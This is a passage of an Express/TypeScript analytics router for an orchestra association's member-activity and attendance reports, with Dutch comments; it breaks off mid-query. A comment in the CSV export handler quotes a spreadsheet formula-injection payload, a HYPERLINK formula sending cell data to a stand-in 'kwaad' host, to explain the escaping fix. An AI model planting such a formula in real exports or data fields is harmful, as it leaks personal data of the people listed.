import { Router, Response } from 'express';
import { authenticateToken, requireRole, AuthRequest } from '../middleware/auth';
import { asyncHandler } from '../middleware/errorHandler';
import { cacheMiddleware } from '../middleware/cache';
import repertoireStats from '../services/repertoireStats';
import db from '../database/connection';
import logger from '../utils/logger';
import { bijlageKopregel } from '../utils/contentDisposition';
import { csvBestand } from '../utils/csv';

const router = Router();

// Analytics endpoints run heavy aggregation queries. Responses are
// association-scoped, so the cache varies by association (default). A short
// TTL keeps dashboards responsive while bounding staleness; there are no
// mutation endpoints in this router (data derives from activity/attendance
// logs), so time-based expiry is the invalidation strategy.
// The CSV export endpoint is intentionally not cached (non-JSON response,
// and exports should always reflect current data).
const analyticsCache = cacheMiddleware({ ttlSeconds: 180 });

// =============================================================================
// MEMBER ACTIVITY REPORTS (Admin only)
// =============================================================================

interface ActivityOverview {
  activeUsersThisWeek: number;
  activeUsersThisMonth: number;
  totalDownloads: number;
  totalViews: number;
  totalPracticeSessions: number;
  totalPracticeMinutes: number;
  totalAudioPlays: number;
  loginCount: number;
}

interface MemberActivity {
  userId: string;
  userName: string;
  email: string;
  lastLogin: string | null;
  downloads: number;
  views: number;
  practiceSessions: number;
  practiceMinutes: number;
  audioPlays: number;
  totalActions: number;
}

interface ContentActivity {
  contentId: string;
  contentTitle: string;
  contentType: string;
  arranger: string | null;
  downloads: number;
  views: number;
  audioPlays: number;
  totalAccess: number;
}

/**
 * @swagger
 * /analytics/activity/overview:
 *   get:
 *     summary: Get overall activity statistics (admin only)
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: dateFrom
 *         schema:
 *           type: string
 *         description: Start date (ISO 8601)
 *       - in: query
 *         name: dateTo
 *         schema:
 *           type: string
 *         description: End date (ISO 8601)
 *     responses:
 *       200:
 *         description: Activity overview statistics
 */
router.get(
  '/activity/overview',
  authenticateToken,
  requireRole('admin'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { dateFrom, dateTo } = req.query;
    const associationId = req.user!.associationId!;

    // Default date range: last 30 days
    const endDate = dateTo ? String(dateTo) : new Date().toISOString().split('T')[0];
    const startDate = dateFrom
      ? String(dateFrom)
      : (() => {
          const d = new Date();
          d.setDate(d.getDate() - 30);
          return d.toISOString().split('T')[0];
        })();

    // Active users this week
    const weekAgo = new Date();
    weekAgo.setDate(weekAgo.getDate() - 7);
    const weekAgoStr = weekAgo.toISOString().split('T')[0];

    const activeUsersWeek = db
      .prepare(
        `
    SELECT COUNT(DISTINCT al.user_id) as count
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE u.association_id = ? AND al.created_at >= ?
  `,
      )
      .get(associationId, weekAgoStr) as { count: number };

    // Active users this month
    const monthAgo = new Date();
    monthAgo.setDate(monthAgo.getDate() - 30);
    const monthAgoStr = monthAgo.toISOString().split('T')[0];

    const activeUsersMonth = db
      .prepare(
        `
    SELECT COUNT(DISTINCT al.user_id) as count
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE u.association_id = ? AND al.created_at >= ?
  `,
      )
      .get(associationId, monthAgoStr) as { count: number };

    // Activity counts by type within date range
    const activityCounts = db
      .prepare(
        `
    SELECT
      SUM(CASE WHEN al.action_type = 'download' THEN 1 ELSE 0 END) as downloads,
      SUM(CASE WHEN al.action_type = 'view' THEN 1 ELSE 0 END) as views,
      SUM(CASE WHEN al.action_type = 'play_audio' THEN 1 ELSE 0 END) as audio_plays,
      SUM(CASE WHEN al.action_type = 'login' THEN 1 ELSE 0 END) as logins
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE u.association_id = ?
      AND al.created_at >= ? AND al.created_at <= ?
  `,
      )
      .get(associationId, startDate, endDate + ' 23:59:59') as {
      downloads: number;
      views: number;
      audio_plays: number;
      logins: number;
    };

    // Practice stats
    const practiceStats = db
      .prepare(
        `
    SELECT
      COUNT(*) as sessions,
      COALESCE(SUM(pl.duration_minutes), 0) as total_minutes
    FROM practice_logs pl
    JOIN users u ON pl.user_id = u.id
    WHERE u.association_id = ?
      AND pl.practiced_at >= ? AND pl.practiced_at <= ?
  `,
      )
      .get(associationId, startDate, endDate + ' 23:59:59') as {
      sessions: number;
      total_minutes: number;
    };

    const overview: ActivityOverview = {
      activeUsersThisWeek: activeUsersWeek.count,
      activeUsersThisMonth: activeUsersMonth.count,
      totalDownloads: activityCounts.downloads || 0,
      totalViews: activityCounts.views || 0,
      totalPracticeSessions: practiceStats.sessions || 0,
      totalPracticeMinutes: practiceStats.total_minutes || 0,
      totalAudioPlays: activityCounts.audio_plays || 0,
      loginCount: activityCounts.logins || 0,
    };

    res.json({
      overview,
      dateRange: { from: startDate, to: endDate },
    });
  }),
);

/**
 * @swagger
 * /analytics/activity/by-member:
 *   get:
 *     summary: Get activity breakdown per member (admin only)
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: dateFrom
 *         schema:
 *           type: string
 *       - in: query
 *         name: dateTo
 *         schema:
 *           type: string
 *       - in: query
 *         name: anonymize
 *         schema:
 *           type: boolean
 *         description: Anonymize member names for privacy
 *       - in: query
 *         name: sortBy
 *         schema:
 *           type: string
 *           enum: [totalActions, downloads, views, practiceMinutes, lastLogin]
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 50
 *     responses:
 *       200:
 *         description: Per-member activity data
 */
router.get(
  '/activity/by-member',
  authenticateToken,
  requireRole('admin'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { dateFrom, dateTo, anonymize, sortBy = 'totalActions', limit = '50' } = req.query;
    const associationId = req.user!.associationId!;

    const endDate = dateTo ? String(dateTo) : new Date().toISOString().split('T')[0];
    const startDate = dateFrom
      ? String(dateFrom)
      : (() => {
          const d = new Date();
          d.setDate(d.getDate() - 30);
          return d.toISOString().split('T')[0];
        })();

    // Get all active users with their activity stats
    const members = db
      .prepare(
        `
    SELECT
      u.id,
      u.first_name || ' ' || u.last_name as name,
      u.email,
      u.last_login,
      COALESCE(activity.downloads, 0) as downloads,
      COALESCE(activity.views, 0) as views,
      COALESCE(activity.audio_plays, 0) as audio_plays,
      COALESCE(practice.sessions, 0) as practice_sessions,
      COALESCE(practice.total_minutes, 0) as practice_minutes
    FROM users u
    LEFT JOIN (
      SELECT
        al.user_id,
        SUM(CASE WHEN al.action_type = 'download' THEN 1 ELSE 0 END) as downloads,
        SUM(CASE WHEN al.action_type = 'view' THEN 1 ELSE 0 END) as views,
        SUM(CASE WHEN al.action_type = 'play_audio' THEN 1 ELSE 0 END) as audio_plays
      FROM activity_log al
      WHERE al.created_at >= ? AND al.created_at <= ?
      GROUP BY al.user_id
    ) activity ON u.id = activity.user_id
    LEFT JOIN (
      SELECT
        pl.user_id,
        COUNT(*) as sessions,
        SUM(pl.duration_minutes) as total_minutes
      FROM practice_logs pl
      WHERE pl.practiced_at >= ? AND pl.practiced_at <= ?
      GROUP BY pl.user_id
    ) practice ON u.id = practice.user_id
    WHERE u.association_id = ? AND u.status = 'active'
  `,
      )
      .all(startDate, endDate + ' 23:59:59', startDate, endDate + ' 23:59:59', associationId) as any[];

    // Calculate total actions and sort
    let results: MemberActivity[] = members.map((m, index) => ({
      userId: anonymize === 'true' ? `member_${index + 1}` : m.id,
      userName: anonymize === 'true' ? `Member ${index + 1}` : m.name,
      email: anonymize === 'true' ? '***@***' : m.email,
      lastLogin: m.last_login,
      downloads: m.downloads,
      views: m.views,
      practiceSessions: m.practice_sessions,
      practiceMinutes: m.practice_minutes,
      audioPlays: m.audio_plays,
      totalActions: m.downloads + m.views + m.audio_plays + m.practice_sessions,
    }));

    // Sort by specified field
    const sortField = String(sortBy);
    results.sort((a, b) => {
      switch (sortField) {
        case 'downloads':
          return b.downloads - a.downloads;
        case 'views':
          return b.views - a.views;
        case 'practiceMinutes':
          return b.practiceMinutes - a.practiceMinutes;
        case 'lastLogin':
          if (!a.lastLogin && !b.lastLogin) return 0;
          if (!a.lastLogin) return 1;
          if (!b.lastLogin) return -1;
          return new Date(b.lastLogin).getTime() - new Date(a.lastLogin).getTime();
        default:
          return b.totalActions - a.totalActions;
      }
    });

    // Apply limit
    const limitNum = Math.min(parseInt(String(limit)) || 50, 500);
    results = results.slice(0, limitNum);

    res.json({
      members: results,
      total: members.length,
      dateRange: { from: startDate, to: endDate },
      anonymized: anonymize === 'true',
    });
  }),
);

/**
 * @swagger
 * /analytics/activity/by-content:
 *   get:
 *     summary: Get most accessed content (admin only)
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: dateFrom
 *         schema:
 *           type: string
 *       - in: query
 *         name: dateTo
 *         schema:
 *           type: string
 *       - in: query
 *         name: contentType
 *         schema:
 *           type: string
 *           enum: [music_piece, music_title, music_list, audio_recording]
 *       - in: query
 *         name: limit
 *         schema:
 *           type: integer
 *           default: 50
 *     responses:
 *       200:
 *         description: Most accessed content
 */
router.get(
  '/activity/by-content',
  authenticateToken,
  requireRole('admin'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { dateFrom, dateTo, contentType, limit = '50' } = req.query;
    const associationId = req.user!.associationId!;

    const endDate = dateTo ? String(dateTo) : new Date().toISOString().split('T')[0];
    const startDate = dateFrom
      ? String(dateFrom)
      : (() => {
          const d = new Date();
          d.setDate(d.getDate() - 30);
          return d.toISOString().split('T')[0];
        })();

    // Build entity type filter
    let entityTypeFilter = '';
    if (contentType) {
      entityTypeFilter = 'AND al.entity_type = ?';
    }

    const params: unknown[] = [startDate, endDate + ' 23:59:59', associationId];
    if (contentType) {
      params.push(String(contentType));
    }
    params.push(parseInt(String(limit)) || 50);

    // Get content with activity counts
    const content = db
      .prepare(
        `
    SELECT
      al.entity_type,
      al.entity_id,
      SUM(CASE WHEN al.action_type = 'download' THEN 1 ELSE 0 END) as downloads,
      SUM(CASE WHEN al.action_type = 'view' THEN 1 ELSE 0 END) as views,
      SUM(CASE WHEN al.action_type = 'play_audio' THEN 1 ELSE 0 END) as audio_plays,
      COUNT(*) as total_access,
      -- deleted_at hoort in deze subquery's: muziekstukken, titels en lijsten
      -- worden zacht verwijderd. Zonder die voorwaarde komt de titel er nog
      -- gewoon uit en blijft een verwijderd stuk in het overzicht staan, ook
      -- al filtert de route hieronder op een lege titel met de bedoeling
      -- verwijderde inhoud weg te laten.
      CASE
        WHEN al.entity_type = 'music_piece' THEN (SELECT mp.title FROM music_pieces mp WHERE mp.id = al.entity_id AND mp.deleted_at IS NULL)
        WHEN al.entity_type = 'music_title' THEN (SELECT mt.title FROM music_titles mt WHERE mt.id = al.entity_id AND mt.deleted_at IS NULL)
        WHEN al.entity_type = 'music_list' THEN (SELECT ml.name FROM music_lists ml WHERE ml.id = al.entity_id AND ml.deleted_at IS NULL)
        WHEN al.entity_type = 'audio_recording' THEN (SELECT ar.title FROM audio_recordings ar WHERE ar.id = al.entity_id)
        ELSE NULL
      END as content_title,
      CASE
        WHEN al.entity_type = 'music_piece' THEN (SELECT mp.arranger FROM music_pieces mp WHERE mp.id = al.entity_id AND mp.deleted_at IS NULL)
        WHEN al.entity_type = 'music_title' THEN (SELECT mt.arranger FROM music_titles mt WHERE mt.id = al.entity_id AND mt.deleted_at IS NULL)
        ELSE NULL
      END as arranger
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE al.created_at >= ? AND al.created_at <= ?
      AND u.association_id = ?
      ${entityTypeFilter}
    GROUP BY al.entity_type, al.entity_id
    ORDER BY total_access DESC
    LIMIT ?
  `,
      )
      .all(...params) as any[];

    const results: ContentActivity[] = content
      .filter((c) => c.content_title) // Filter out deleted content
      .map((c) => ({
        contentId: c.entity_id,
        contentTitle: c.content_title,
        contentType: c.entity_type,
        arranger: c.arranger,
        downloads: c.downloads || 0,
        views: c.views || 0,
        audioPlays: c.audio_plays || 0,
        totalAccess: c.total_access || 0,
      }));

    res.json({
      content: results,
      dateRange: { from: startDate, to: endDate },
    });
  }),
);

/**
 * @swagger
 * /analytics/activity/downloads:
 *   get:
 *     summary: Get download statistics (admin only)
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: dateFrom
 *         schema:
 *           type: string
 *       - in: query
 *         name: dateTo
 *         schema:
 *           type: string
 *       - in: query
 *         name: groupBy
 *         schema:
 *           type: string
 *           enum: [day, week, month]
 *           default: day
 *     responses:
 *       200:
 *         description: Download statistics over time
 */
router.get(
  '/activity/downloads',
  authenticateToken,
  requireRole('admin'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { dateFrom, dateTo, groupBy = 'day' } = req.query;
    const associationId = req.user!.associationId!;

    const endDate = dateTo ? String(dateTo) : new Date().toISOString().split('T')[0];
    const startDate = dateFrom
      ? String(dateFrom)
      : (() => {
          const d = new Date();
          d.setDate(d.getDate() - 30);
          return d.toISOString().split('T')[0];
        })();

    // Date grouping format
    let dateFormat: string;
    switch (groupBy) {
      case 'week':
        dateFormat = "strftime('%Y-W%W', al.created_at)";
        break;
      case 'month':
        dateFormat = "strftime('%Y-%m', al.created_at)";
        break;
      default:
        dateFormat = 'date(al.created_at)';
    }

    const downloads = db
      .prepare(
        `
    SELECT
      ${dateFormat} as period,
      COUNT(*) as download_count,
      COUNT(DISTINCT al.user_id) as unique_users,
      COUNT(DISTINCT al.entity_id) as unique_items
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE al.action_type = 'download'
      AND al.created_at >= ? AND al.created_at <= ?
      AND u.association_id = ?
    GROUP BY period
    ORDER BY period ASC
  `,
      )
      .all(startDate, endDate + ' 23:59:59', associationId) as any[];

    // Top downloaded pieces
    const topDownloads = db
      .prepare(
        `
    SELECT
      al.entity_id,
      CASE
        WHEN al.entity_type = 'music_piece' THEN (SELECT mp.title FROM music_pieces mp WHERE mp.id = al.entity_id)
        WHEN al.entity_type = 'music_title' THEN (SELECT mt.title FROM music_titles mt WHERE mt.id = al.entity_id)
        ELSE NULL
      END as title,
      al.entity_type,
      COUNT(*) as download_count,
      COUNT(DISTINCT al.user_id) as unique_downloaders
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE al.action_type = 'download'
      AND al.created_at >= ? AND al.created_at <= ?
      AND u.association_id = ?
    GROUP BY al.entity_id, al.entity_type
    ORDER BY download_count DESC
    LIMIT 20
  `,
      )
      .all(startDate, endDate + ' 23:59:59', associationId) as any[];

    res.json({
      timeline: downloads.map((d) => ({
        period: d.period,
        downloadCount: d.download_count,
        uniqueUsers: d.unique_users,
        uniqueItems: d.unique_items,
      })),
      topDownloads: topDownloads
        .filter((d) => d.title)
        .map((d) => ({
          entityId: d.entity_id,
          title: d.title,
          entityType: d.entity_type,
          downloadCount: d.download_count,
          uniqueDownloaders: d.unique_downloaders,
        })),
      dateRange: { from: startDate, to: endDate },
      groupBy,
    });
  }),
);

/**
 * @swagger
 * /analytics/activity/engagement:
 *   get:
 *     summary: Get engagement metrics (admin only)
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: dateFrom
 *         schema:
 *           type: string
 *       - in: query
 *         name: dateTo
 *         schema:
 *           type: string
 *     responses:
 *       200:
 *         description: Engagement metrics
 */
router.get(
  '/activity/engagement',
  authenticateToken,
  requireRole('admin'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { dateFrom, dateTo } = req.query;
    const associationId = req.user!.associationId!;

    const endDate = dateTo ? String(dateTo) : new Date().toISOString().split('T')[0];
    const startDate = dateFrom
      ? String(dateFrom)
      : (() => {
          const d = new Date();
          d.setDate(d.getDate() - 30);
          return d.toISOString().split('T')[0];
        })();

    // Total active members
    const totalMembers = db
      .prepare(
        `
    SELECT COUNT(*) as count FROM users WHERE association_id = ? AND status = 'active'
  `,
      )
      .get(associationId) as { count: number };

    // Members who logged in during period
    const loggedInMembers = db
      .prepare(
        `
    SELECT COUNT(DISTINCT user_id) as count
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE al.action_type = 'login'
      AND al.created_at >= ? AND al.created_at <= ?
      AND u.association_id = ?
  `,
      )
      .get(startDate, endDate + ' 23:59:59', associationId) as { count: number };

    // Members who practiced during period
    const practicingMembers = db
      .prepare(
        `
    SELECT COUNT(DISTINCT pl.user_id) as count
    FROM practice_logs pl
    JOIN users u ON pl.user_id = u.id
    WHERE pl.practiced_at >= ? AND pl.practiced_at <= ?
      AND u.association_id = ?
  `,
      )
      .get(startDate, endDate + ' 23:59:59', associationId) as { count: number };

    // Members who downloaded during period
    const downloadingMembers = db
      .prepare(
        `
    SELECT COUNT(DISTINCT al.user_id) as count
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE al.action_type = 'download'
      AND al.created_at >= ? AND al.created_at <= ?
      AND u.association_id = ?
  `,
      )
      .get(startDate, endDate + ' 23:59:59', associationId) as { count: number };

    // Activity heatmap (by day of week and hour)
    const activityHeatmap = db
      .prepare(
        `
    SELECT
      CAST(strftime('%w', al.created_at) AS INTEGER) as day_of_week,
      CAST(strftime('%H', al.created_at) AS INTEGER) as hour,
      COUNT(*) as activity_count
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE al.created_at >= ? AND al.created_at <= ?
      AND u.association_id = ?
    GROUP BY day_of_week, hour
    ORDER BY day_of_week, hour
  `,
      )
      .all(startDate, endDate + ' 23:59:59', associationId) as any[];

    // Daily activity trend
    const dailyTrend = db
      .prepare(
        `
    SELECT
      date(al.created_at) as date,
      COUNT(*) as total_actions,
      COUNT(DISTINCT al.user_id) as active_users
    FROM activity_log al
    JOIN users u ON al.user_id = u.id
    WHERE al.created_at >= ? AND al.created_at <= ?
      AND u.association_id = ?
    GROUP BY date(al.created_at)
    ORDER BY date ASC
  `,
      )
      .all(startDate, endDate + ' 23:59:59', associationId) as any[];

    // Never logged in members
    const neverLoggedIn = db
      .prepare(
        `
    SELECT COUNT(*) as count
    FROM users
    WHERE association_id = ? AND status = 'active' AND last_login IS NULL
  `,
      )
      .get(associationId) as { count: number };

    // Inactive members (no activity in period)
    const inactiveMembers = db
      .prepare(
        `
    SELECT COUNT(*) as count
    FROM users u
    WHERE u.association_id = ? AND u.status = 'active'
      AND u.id NOT IN (
        SELECT DISTINCT user_id FROM activity_log
        WHERE created_at >= ? AND created_at <= ?
      )
  `,
      )
      .get(associationId, startDate, endDate + ' 23:59:59') as { count: number };

    res.json({
      metrics: {
        totalMembers: totalMembers.count,
        loggedInMembers: loggedInMembers.count,
        loginRate: totalMembers.count > 0 ? Math.round((loggedInMembers.count / totalMembers.count) * 100) : 0,
        practicingMembers: practicingMembers.count,
        practiceRate: totalMembers.count > 0 ? Math.round((practicingMembers.count / totalMembers.count) * 100) : 0,
        downloadingMembers: downloadingMembers.count,
        downloadRate: totalMembers.count > 0 ? Math.round((downloadingMembers.count / totalMembers.count) * 100) : 0,
        neverLoggedIn: neverLoggedIn.count,
        inactiveMembers: inactiveMembers.count,
      },
      heatmap: activityHeatmap.map((h) => ({
        dayOfWeek: h.day_of_week,
        hour: h.hour,
        count: h.activity_count,
      })),
      dailyTrend: dailyTrend.map((d) => ({
        date: d.date,
        totalActions: d.total_actions,
        activeUsers: d.active_users,
      })),
      dateRange: { from: startDate, to: endDate },
    });
  }),
);

/**
 * @swagger
 * /analytics/activity/export:
 *   get:
 *     summary: Export activity report as CSV (admin only)
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: dateFrom
 *         schema:
 *           type: string
 *       - in: query
 *         name: dateTo
 *         schema:
 *           type: string
 *       - in: query
 *         name: reportType
 *         schema:
 *           type: string
 *           enum: [member_activity, content_activity, detailed_log]
 *           default: member_activity
 *       - in: query
 *         name: anonymize
 *         schema:
 *           type: boolean
 *     responses:
 *       200:
 *         description: CSV file download
 */
router.get(
  '/activity/export',
  authenticateToken,
  requireRole('admin'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { dateFrom, dateTo, reportType: rawReportType = 'member_activity', anonymize } = req.query;
    const associationId = req.user!.associationId!;

    const allowedReportTypes = ['member_activity', 'content_activity', 'detailed_log'] as const;
    const reportType =
      typeof rawReportType === 'string' && (allowedReportTypes as readonly string[]).includes(rawReportType)
        ? rawReportType
        : 'member_activity';
    const reportTypeForLog = reportType.replace(/[\r\n]/g, '');

    const endDate = dateTo ? String(dateTo) : new Date().toISOString().split('T')[0];
    const startDate = dateFrom
      ? String(dateFrom)
      : (() => {
          const d = new Date();
          d.setDate(d.getDate() - 30);
          return d.toISOString().split('T')[0];
        })();

    // De drie rapporten werden hier met de hand in elkaar gezet: elk tekstveld
    // kreeg aanhalingstekens omheen, maar de aanhalingstekens erin werden niet
    // verdubbeld en er was geen bescherming tegen formules. Allebei fout, en
    // allebei bij de ontvanger:
    //
    // - Een lid dat `Jan "Bassie" de Vries` heet sloot zijn eigen veld
    //   halverwege af, waarna elke volgende kolom van die rij een plaats
    //   opschoof - downloads kwamen onder e-mail terecht.
    // - Een stuktitel als `=HYPERLINK("http://kwaad/"&A1,"klik")` wordt door
    //   Excel, LibreOffice en Google Sheets uitgevoerd zodra iemand het bestand
    //   opent, en die ziet alleen een linkje. Namen en e-mailadressen van alle
    //   leden staan in ditzelfde bestand.
    //
    // csvBestand doet allebei. Het scheidingsteken blijft de komma, want dat is
    // wat deze export altijd al gebruikte.
    let csvContent = '';
    // reportType komt uit een vaste lijst, maar startDate en endDate zijn
    // ongefilterde queryparameters (String(dateFrom), geen datumcontrole).
    // Met de hand samengesteld liet een teken boven U+00FF daarin Node de hele
    // kopregel weigeren met ERR_INVALID_CHAR: een foutmelding 500 in plaats
    // van de export.
    const filename = `activity-report-${reportType}-${startDate}-to-${endDate}.csv`;

    switch (reportType) {
      case 'member_activity': {
        const kopregel = [
          'Member ID',
          'Member Name',
          'Email',
          'Downloads',
          'Views',
          'Audio Plays',
          'Practice Sessions',
          'Practice Minutes',
          'Total Actions',
        ];

        const members = db
          .prepare(
            `
        SELECT
          u.id,
          u.first_name || ' ' || u.last_name as name,
          u.email,
          COALESCE(activity.downloads, 0) as downloads,
          COALESCE(activity.views, 0) as views,
          COALESCE(activity.audio_plays, 0) as audio_plays,
          COALESCE(practice.sessions, 0) as practice_sessions,
          COALESCE(practice.total_minutes, 0) as practice_minutes
        FROM users u
        LEFT JOIN (
          SELECT
            al.user_id,
            SUM(CASE WHEN al.action_type = 'download' THEN 1 ELSE 0 END) as downloads,
            SUM(CASE WHEN al.action_type = 'view' THEN 1 ELSE 0 END) as views,
            SUM(CASE WHEN al.action_type = 'play_audio' THEN 1 ELSE 0 END) as audio_plays
          FROM activity_log al
          WHERE al.created_at >= ? AND al.created_at <= ?
          GROUP BY al.user_id
        ) activity ON u.id = activity.user_id
        LEFT JOIN (
          SELECT
            pl.user_id,
            COUNT(*) as sessions,
            SUM(pl.duration_minutes) as total_minutes
          FROM practice_logs pl
          WHERE pl.practiced_at >= ? AND pl.practiced_at <= ?
          GROUP BY pl.user_id
        ) practice ON u.id = practice.user_id
        WHERE u.association_id = ? AND u.status = 'active'
        ORDER BY (COALESCE(activity.downloads, 0) + COALESCE(activity.views, 0) + COALESCE(activity.audio_plays, 0)) DESC
      `,
          )
          .all(startDate, endDate + ' 23:59:59', startDate, endDate + ' 23:59:59', associationId) as any[];

        csvContent = csvBestand(
          kopregel,
          members.map((m, index) => {
            const memberId = anonymize === 'true' ? `member_${index + 1}` : m.id;
            const memberName = anonymize === 'true' ? `Member ${index + 1}` : m.name;
            const email = anonymize === 'true' ? '***@***' : m.email;
            const total = m.downloads + m.views + m.audio_plays + m.practice_sessions;
            return [
              memberId,
              memberName,
              email,
              m.downloads,
              m.views,
              m.audio_plays,
              m.practice_sessions,
              m.practice_minutes,
              total,
            ];
          }),
        );
        break;
      }

      case 'content_activity': {
        const kopregel = [
          'Content ID',
          'Title',
          'Type',
          'Arranger',
          'Downloads',
          'Views',
          'Audio Plays',
          'Total Access',
        ];

        const content = db
          .prepare(
            `
        SELECT
          al.entity_type,
          al.entity_id,
          SUM(CASE WHEN al.action_type = 'download' THEN 1 ELSE 0 END) as downloads,
          SUM(CASE WHEN al.action_type = 'view' THEN 1 ELSE 0 END) as views,
          SUM(CASE WHEN al.action_type = 'play_audio' THEN 1 ELSE 0 END) as audio_plays,
          COUNT(*) as total_access,
          -- Zelfde reden als bij /activity/by-content: zonder deze voorwaarde
          -- staat een zacht verwijderd stuk gewoon in de export.
          CASE
            WHEN al.entity_type = 'music_piece' THEN (SELECT mp.title FROM music_pieces mp WHERE mp.id = al.entity_id AND mp.deleted_at IS NULL)
            WHEN al.entity_type = 'music_title' THEN (SELECT mt.title FROM music_titles mt WHERE mt.id = al.entity_id AND mt.deleted_at IS NULL)
            ELSE NULL
          END as title,
          CASE
            WHEN al.entity_type = 'music_piece' THEN (SELECT mp.arranger FROM music_pieces mp WHERE mp.id = al.entity_id AND mp.deleted_at IS NULL)
            WHEN al.entity_type = 'music_title' THEN (SELECT mt.arranger FROM music_titles mt WHERE mt.id = al.entity_id AND mt.deleted_at IS NULL)
            ELSE NULL
          END as arranger
        FROM activity_log al
        JOIN users u ON al.user_id = u.id
        WHERE al.created_at >= ? AND al.created_at <= ?
          AND u.association_id = ?
        GROUP BY al.entity_type, al.entity_id
        ORDER BY total_access DESC
      `,
          )
          .all(startDate, endDate + ' 23:59:59', associationId) as any[];

        csvContent = csvBestand(
          kopregel,
          content
            .filter((c) => c.title)
            .map((c) => [
              c.entity_id,
              c.title,
              c.entity_type,
              c.arranger,
              c.downloads || 0,
              c.views || 0,
              c.audio_plays || 0,
              c.total_access,
            ]),
        );
        break;
      }

      case 'detailed_log': {
        const kopregel = [
          'Date',
          'Time',
          'Member ID',
          'Member Name',
          'Action',
          'Content Type',
          'Content ID',
          'Content Title',
        ];

        const logs = db
          .prepare(
            `
        SELECT
          al.created_at,
          al.user_id,
          u.first_name || ' ' || u.last_name as user_name,
          al.action_type,
          al.entity_type,
          al.entity_id,
          CASE
            WHEN al.entity_type = 'music_piece' THEN (SELECT mp.title FROM music_pieces mp WHERE mp.id = al.entity_id)
            WHEN al.entity_type = 'music_title' THEN (SELECT mt.title FROM music_titles mt WHERE mt.id = al.entity_id)
            WHEN al.entity_type = 'music_list' THEN (SELECT ml.name FROM music_lists ml WHERE ml.id = al.entity_id)
            ELSE NULL
          END as content_title
        FROM activity_log al
        JOIN users u ON al.user_id = u.id
        WHERE al.created_at >= ? AND al.created_at <= ?
          AND u.association_id = ?
        ORDER BY al.created_at DESC
        LIMIT 10000
      `,
          )
          .all(startDate, endDate + ' 23:59:59', associationId) as any[];

        csvContent = csvBestand(
          kopregel,
          logs.map((l, index) => {
            const date = l.created_at.split('T')[0];
            const time = l.created_at.split('T')[1]?.substring(0, 8) || '';
            const memberId = anonymize === 'true' ? `member_${index + 1}` : l.user_id;
            const memberName = anonymize === 'true' ? `Member ${index + 1}` : l.user_name;
            return [date, time, memberId, memberName, l.action_type, l.entity_type, l.entity_id, l.content_title];
          }),
        );
        break;
      }
    }

    logger.info(`Activity report exported by user ${req.user!.id}: ${reportTypeForLog}`);

    res.setHeader('Content-Type', 'text/csv; charset=utf-8');
    res.setHeader('Content-Disposition', bijlageKopregel(filename, 'activity-report.csv'));
    res.send('\uFEFF' + csvContent); // Add BOM for Excel compatibility
  }),
);

// =============================================================================
// ATTENDANCE ANALYTICS
// =============================================================================

interface AttendanceOverview {
  avgAttendanceRate: number;
  totalMembers: number;
  totalRehearsals: number;
  acceptedCount: number;
  declinedCount: number;
  currentMonthRate: number;
  previousMonthRate: number;
  trend: number;
}

interface AttendanceTrend {
  month: string;
  attendanceRate: number;
  uniqueAttendees: number;
  totalRehearsals: number;
}

interface SectionAttendance {
  instrumentId: string;
  instrument: string;
  attendanceRate: number;
  memberCount: number;
  totalResponses: number;
}

interface AtRiskMember {
  id: string;
  firstName: string;
  lastName: string;
  recentRate: number;
  previousRate: number;
  trend: number;
  riskLevel: 'high' | 'medium' | 'low';
}

interface MemberAttendanceStats {
  id: string;
  firstName: string;
  lastName: string;
  attendanceRate: number;
  presentCount: number;
  totalCount: number;
  instrument: string | null;
}

interface AttendancePrediction {
  rehearsalId: string;
  date: string;
  predictedCount: number;
  predictedRate: number;
  dayOfWeek: number;
  understaffedSections: { instrument: string; expected: number; needed: number }[];
}

/**
 * @swagger
 * /analytics/attendance/overview:
 *   get:
 *     summary: Get overall attendance statistics
 *     tags: [Analytics]
 *     security:
 *       - bearerAuth: []
 *     parameters:
 *       - in: query
 *         name: orchestraId
 *         schema:
 *           type: string
 *         description: Filter by orchestra ID
 *     responses:
 *       200:
 *         description: Attendance overview statistics
 */
router.get(
  '/attendance/overview',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  analyticsCache,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { orchestraId } = req.query;
    const associationId = req.user!.associationId!;

    // Build orchestra filter for rehearsals query
    let orchestraFilter = '';
    const params: unknown[] = [associationId];
    if (orchestraId) {
      orchestraFilter = ' AND r.orchestra_id = ?';
      params.push(orchestraId);
    }

    // De opkomst van de laatste zes maanden. Tot en met vandaag, zoals overal in
    // deze cijfers: een aanmelding voor een repetitie die nog komt is geen opkomst.
    const overallStats = db
      .prepare(
        `
    SELECT
      COUNT(CASE WHEN a.status = 'accepted' THEN 1 END) as accepted_count,
      COUNT(CASE WHEN a.status = 'declined' THEN 1 END) as declined_count,
      COUNT(CASE WHEN a.status IN ('accepted', 'declined') THEN 1 END) as total_responses,
      COUNT(DISTINCT a.user_id) as total_members,
      COUNT(DISTINCT a.rehearsal_id) as total_rehearsals,
